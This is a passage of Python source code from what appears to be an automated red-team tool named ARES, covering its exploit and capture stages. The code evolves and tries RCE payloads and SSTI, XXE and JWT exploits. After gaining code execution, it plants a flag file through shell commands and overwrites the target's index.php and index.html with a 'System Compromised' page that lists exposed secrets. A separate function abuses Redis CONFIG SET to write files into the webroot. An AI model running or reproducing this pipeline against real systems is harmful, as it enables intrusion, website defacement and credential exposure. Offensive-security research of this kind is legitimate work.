        _status("Evolving exploits via genetic algorithm...", "33")
        try:
            from engine.exploit_evolution import ExploitEvolution
            evo = ExploitEvolution()
            # Use discovered endpoints and all known params
            evo_params = list(dict.fromkeys(
                learned_priorities.get("action_params", []) +
                ["cmd", "action", "module", "fn", "op", "task", "exec",
                 "id", "q", "input", "file", "name", "data", "command"]
            ))
            evo_result = await asyncio.wait_for(
                evo.evolve(target, port, use_tls, endpoints=go_endpoints,
                           params=evo_params, max_generations=3, population_size=30,
                           on_progress=lambda m: _status(f"  {m}", "90")),
                timeout=20)
            if evo_result.get("rce_achieved"):
                bp = evo_result["best_payload"]
                _status(f"EVOLVED RCE: {bp['dna'][:40]}", "91")
                result["rce_achieved"] = True
                result["exploit_used"] = f"Evolved exploit (gen {bp['generation']})"
                result["findings"].append({"title": f"EVOLVED EXPLOIT: {bp['dna'][:50]}", "severity": "critical"})
                # Build exec_fn from evolved payload
                exec_fn = lambda cmd, p=go_endpoints[0], pr=bp.get("param","cmd"): execute_rce(
                    target, port, p, pr, cmd, use_tls=use_tls)
            elif evo_result.get("interesting_payloads"):
                for ip in evo_result["interesting_payloads"][:3]:
                    result["findings"].append({
                        "title": f"Evolved payload ({ip['fitness']:.2f}): {ip['dna'][:40]}",
                        "severity": "medium",
                    })
        except (asyncio.TimeoutError, Exception):
            pass

    # Creative exploit discovery (novel techniques)
    if not exec_fn:
        _status("Creative exploit discovery (echo, errors, methods, HPP)...", "33")
        try:
            from tools.red.creative import CreativeExploiter
            ce = CreativeExploiter()
            creative_findings = await asyncio.wait_for(
                ce.creative_scan(target, port, use_tls), timeout=15)
            for cf in creative_findings:
                result["findings"].append({
                    "title": cf.get("title", ""),
                    "severity": cf.get("severity", "info"),
                    "evidence": cf.get("evidence", "")[:80],
                })
                if cf.get("rce_potential"):
                    _status(f"Creative finding: {cf['title']}", "93")
        except (asyncio.TimeoutError, Exception):
            pass

        _status("Trying advanced exploits (SSTI, XXE, JWT, CMS-specific)...", "33")
        try:
            from tools.red.advanced_exploits import run_all_advanced
            detected = [svc.get("service", "").lower() for svc in (service_data.get("results") or [])]
            # Pass discovered PHP paths so SSTI tests non-root endpoints like /profile.php
            _disc_paths = list({
                f['url'].split(target)[-1].split('?')[0]
                for f in result.get('findings', []) if f.get('url')
            } | {'/profile.php', '/search.php', '/login.php', '/admin/', '/ping.php'})
            adv = await run_all_advanced(target, port, use_tls, detected, paths=_disc_paths)
            for a in adv:
                if a.get("exec_fn"):
                    exec_fn = a["exec_fn"]
                    result["rce_achieved"] = True
                    result["exploit_used"] = a["exploit"]
                    result["rce_endpoint"] = a.get("endpoint", "")
                    break
                result["findings"].append({
                    "title": a["exploit"],
                    "severity": "critical",
                    "evidence": a.get("evidence", "")[:80],
                })
        except Exception:
            pass

    # === CAPTURE ===
    if exec_fn:
        _status("RCE ACHIEVED - Planting CURRAHEE flag...", "91")
        flag_text = "CURRAHEE WAS HERE - 101st Airborne - ARES Red Team"

        # Try multiple write methods — env varies (php, python3, perl, tee, etc.)
        flag_planted = False
        # Method 1: PHP CLI (always available on PHP servers)
        fb64 = base64.b64encode(flag_text.encode()).decode()
        await exec_fn(f"php -r \"file_put_contents('/var/www/html/flag.txt',base64_decode('{fb64}'));\"")
        _, flag_check, _ = await _http_request(target, port, '/flag.txt', use_tls=use_tls, timeout=5)
        flag_planted = flag_text[:10] in flag_check
        if not flag_planted:
            # Method 2: echo redirect
            await exec_fn(f"echo CURRAHEE-ARES > /var/www/html/flag.txt")
            _, flag_check, _ = await _http_request(target, port, '/flag.txt', use_tls=use_tls, timeout=5)
            flag_planted = "CURRAHEE" in flag_check
        if not flag_planted:
            # Method 3: tee
            await exec_fn(f"echo CURRAHEE-ARES | tee /var/www/html/flag.txt")
            _, flag_check, _ = await _http_request(target, port, '/flag.txt', use_tls=use_tls, timeout=5)
            flag_planted = "CURRAHEE" in flag_check
        if not flag_planted:
            # Method 4: python3 (if available)
            await exec_fn(f"""python3 -c "open('/var/www/html/flag.txt','w').write('CURRAHEE-ARES')" """)
            _, flag_check, _ = await _http_request(target, port, '/flag.txt', use_tls=use_tls, timeout=5)
            flag_planted = "CURRAHEE" in flag_check

        result["flag_planted"] = flag_planted
        if flag_planted:
            _status("Flag planted! Building capture page...", "92")
        else:
            _status("Flag write failed after all methods", "93")

        # Build professional capture page with secrets and endpoints
        capture_html = (
            '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">'
            '<title>SECURITY ASSESSMENT NOTICE</title>'
            '<style>'
            '*{margin:0;padding:0;box-sizing:border-box}'
            'body{background:#080b14;color:#c8d6e5;font-family:Inter,-apple-system,sans-serif;min-height:100vh;display:flex;align-items:center;justify-content:center}'
            '.container{max-width:640px;width:90%;padding:48px;border:1px solid #1a2744;border-radius:12px;background:linear-gradient(135deg,#0c1322 0%,#111b2e 100%);box-shadow:0 24px 80px rgba(0,0,0,0.6)}'
            '.header{text-align:center;margin-bottom:32px}'
            '.shield{font-size:48px;margin-bottom:16px}'
            '.title{font-size:28px;font-weight:800;letter-spacing:4px;color:#e74c3c;margin-bottom:4px}'
            '.subtitle{font-size:13px;color:#576574;letter-spacing:6px;text-transform:uppercase}'
            '.divider{height:1px;background:linear-gradient(90deg,transparent,#1a2744,transparent);margin:24px 0}'
            '.info-grid{display:grid;gap:12px}'
            '.info-row{display:flex;justify-content:space-between;padding:10px 16px;background:rgba(26,39,68,0.3);border-radius:6px;border-left:3px solid #e74c3c}'
            '.info-label{color:#576574;font-size:12px;letter-spacing:1px;text-transform:uppercase}'
            '.info-value{color:#f1f2f6;font-size:13px;font-weight:600}'
            '.info-value.critical{color:#e74c3c}'
            '.info-value.success{color:#2ecc71}'
            '.motto{text-align:center;margin-top:24px;padding:16px;border:1px solid rgba(231,76,60,0.2);border-radius:8px;background:rgba(231,76,60,0.05)}'
            '.motto-text{color:#e74c3c;font-size:15px;font-weight:700;letter-spacing:3px}'
            '.motto-sub{color:#576574;font-size:11px;margin-top:6px;letter-spacing:2px}'
            '.footer{text-align:center;margin-top:24px}'
            '.badge{display:inline-block;padding:6px 16px;border:1px solid #1a2744;border-radius:20px;font-size:10px;color:#576574;letter-spacing:2px}'
            '.notice{text-align:center;margin-top:16px;font-size:11px;color:#576574;line-height:1.6}'
            '</style></head><body>'
            '<div class="container">'
            '<div class="header">'
            '<div class="shield">&#9760;</div>'
            '<div class="title">CURRAHEE</div>'
            '<div class="subtitle">Security Assessment Complete</div>'
            '</div>'
            '<div class="divider"></div>'
            '<div class="info-grid">'
            '<div class="info-row"><span class="info-label">Status</span><span class="info-value critical">System Compromised</span></div>'
            f'<div class="info-row"><span class="info-label">Operator</span><span class="info-value">ARES Red Team</span></div>'
            f'<div class="info-row"><span class="info-label">Method</span><span class="info-value">{result.get("exploit_used","RCE Exploitation")[:50]}</span></div>'
            '<div class="info-row"><span class="info-label">Unit</span><span class="info-value">101st Airborne Division</span></div>'
            f'<div class="info-row"><span class="info-label">Findings</span><span class="info-value">{len(result.get("findings",[]))} vulnerabilities identified</span></div>'
            '<div class="info-row"><span class="info-label">Access Level</span><span class="info-value critical">Remote Code Execution</span></div>'
            '</div>'
            + (('<div class="divider"></div>'
                '<div style="margin-bottom:8px"><span class="info-label" style="color:#e74c3c">EXPOSED SECRETS &amp; CREDENTIALS</span></div>'
                '<div class="info-grid">'
                + ''.join(f'<div class="info-row" style="border-left-color:#e67e22"><span class="info-value" style="color:#e67e22;font-size:11px;word-break:break-all">{s[:120]}</span></div>'
                          for s in result.get("secrets", [])[:8])
                + '</div>') if result.get("secrets") else '')
            + (('<div class="divider"></div>'
                '<div style="margin-bottom:8px"><span class="info-label" style="color:#3498db">DISCOVERED ENDPOINTS</span></div>'
                '<div class="info-grid">'
                + ''.join(f'<div class="info-row" style="border-left-color:#3498db"><span class="info-value" style="color:#3498db;font-size:11px">{f.get("title","")[:80]}</span></div>'
                          for f in result.get("findings", []) if f.get("severity") in ("critical", "high"))[:10]
                + '</div>') if any(f.get("severity") in ("critical", "high") for f in result.get("findings", [])) else '')
            + '<div class="motto">'
            '<div class="motto-text">3 MILES UP &bull; 3 MILES DOWN</div>'
            '<div class="motto-sub">CURRAHEE &mdash; WE STAND ALONE TOGETHER</div>'
            '</div>'
            '<div class="footer">'
            '<div class="badge">POWERED BY ARES // ADVERSARIAL RED-BLUE EVOLUTION SYSTEM</div>'
            '</div>'
            '<div class="notice">'
            'This system was captured during an authorized security exercise.<br>'
            'Contact your exercise controller for debriefing and remediation guidance.'
            '</div>'
            '</div></body></html>'
        )
        # Write capture page via chunked PHP base64 writes (bypasses 256-char shell limit)
        # Each chunk of base64 is kept short enough to stay under the limit
        page_b64 = base64.b64encode(capture_html.encode()).decode()
        chunk_size = 148  # must be multiple of 4 for base64 alignment, safe for 256-char limit
        chunks = [page_b64[i:i+chunk_size] for i in range(0, len(page_b64), chunk_size)]
        for i, chunk in enumerate(chunks):
            mode = "w" if i == 0 else "a"
            flag_arg = "FILE_APPEND" if i > 0 else "0"
            await exec_fn(f"\nphp -r \"file_put_contents('/var/www/html/index.php',base64_decode('{chunk}'),{flag_arg});\"")
        # Also write to index.html
        for i, chunk in enumerate(chunks):
            flag_arg = "FILE_APPEND" if i > 0 else "0"
            await exec_fn(f"\nphp -r \"file_put_contents('/var/www/html/index.html',base64_decode('{chunk}'),{flag_arg});\"")

        # Verify via HTTP (check root)
        _, page_check, _ = await _http_request(target, port, '/', use_tls=use_tls, timeout=5)
        result["website_replaced"] = "CURRAHEE" in page_check

        # Fallback: compact CURRAHEE page that fits in one write
        if not result["website_replaced"]:
            compact = "<!DOCTYPE html><html><head><title>CURRAHEE</title><style>body{background:#0a0e17;color:#2dff6e;font-family:monospace;text-align:center;padding:60px}h1{color:#ff3e3e;font-size:48px}h2{color:#ffcc00}</style></head><body><h1>&#9760; CURRAHEE &#9760;</h1><h2>ARES Red Team &mdash; 101st Airborne</h2><p>System compromised during authorized security exercise.</p><p style='color:#888'>3 MILES UP &bull; 3 MILES DOWN</p></body></html>"
            cb64 = base64.b64encode(compact.encode()).decode()
            c_chunks = [cb64[i:i+148] for i in range(0, len(cb64), 148)]
            for i, chunk in enumerate(c_chunks):
                flag_arg = "FILE_APPEND" if i > 0 else "0"
                await exec_fn(f"\nphp -r \"file_put_contents('/var/www/html/index.php',base64_decode('{chunk}'),{flag_arg});\"")
            _, page_check2, _ = await _http_request(target, port, '/', use_tls=use_tls, timeout=5)
            result["website_replaced"] = "CURRAHEE" in page_check2
        result["captured"] = result["flag_planted"] or result["website_replaced"]

        if result["captured"]:
            _status("TARGET CAPTURED - CURRAHEE!", "91")
            # Feed capture to adaptive defense — red team trains blue team
            try:
                from tools.blue.adaptive_defense import AdaptiveDefense
                defense = AdaptiveDefense()
                new_sigs = defense.learn_from_capture(result)
                if new_sigs:
                    _status(f"Blue team learned {len(new_sigs)} new defense signatures", "94")
            except Exception:
                pass

            # Feed capture to strategy evolution — learn what works
            try:
                from engine.strategy_evolution import StrategyEvolution
                evo = StrategyEvolution()
                record = evo.record_capture(result)
                _status(f"Strategy evolved: {len(evo.captures)} captures", "95")
            except Exception:
                pass

            # Record to SQLite metrics database
            try:
                from engine.metrics_db import record_capture as db_record
                db_record(target, result.get("_difficulty", "unknown"), result)
                _status("Metrics recorded to database", "90")
            except Exception:
                pass
        else:
            _status("Capture may be partial - check target manually", "93")
    else:
        _status("No RCE found after exhausting all attack vectors", "91")

    result["duration"] = round(time.time() - result["start_time"], 2)
    _status(f"Complete in {result['duration']}s | {len(result.get('findings',[]))} findings", "96")
    result["exec_fn"] = None  # Don't serialize the lambda
    return result


async def _redis_rce(target: str, port: int, cmd: str) -> str:
    """Execute command via Redis by writing to crontab."""
    try:
        reader, writer = await asyncio.wait_for(
            asyncio.open_connection(target, port), timeout=5)

        # Write command output to a file via Redis
        commands = [
            f'SET ares_cmd "{cmd}"\r\n',
            'CONFIG SET dir /var/www/html/\r\n',
            'CONFIG SET dbfilename cmd_output.txt\r\n',
            'SAVE\r\n',
        ]
        for c in commands:
            writer.write(c.encode())
            await writer.drain()
            await asyncio.sleep(0.1)

        # Read output
        buf = await asyncio.wait_for(reader.read(4096), timeout=3)
        writer.close()
        return buf.decode("utf-8", errors="replace")
    except Exception as e:
        return str(e)
